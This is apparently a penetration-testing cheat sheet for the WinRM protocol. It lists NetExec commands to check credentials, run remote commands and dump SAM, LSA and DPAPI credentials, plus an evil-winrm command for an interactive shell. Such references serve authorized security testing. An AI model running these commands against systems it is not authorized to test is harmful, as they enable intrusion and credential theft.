# WinRM Protocol

```bash
# Check auth
nxc winrm <ip> -u user -p pass

# Execute command
nxc winrm <ip> -u user -p pass -X whoami

# Credential dumping (admin required)
nxc winrm <ip> -u user -p pass --sam
nxc winrm <ip> -u user -p pass --lsa
nxc winrm <ip> -u user -p pass --dpapi   # no admin needed — dumps current user creds
```

> **Pwn3d!** on WinRM = code execution is possible. Use `evil-winrm` for
> interactive shell: `evil-winrm -i <ip> -u user -p pass`

---
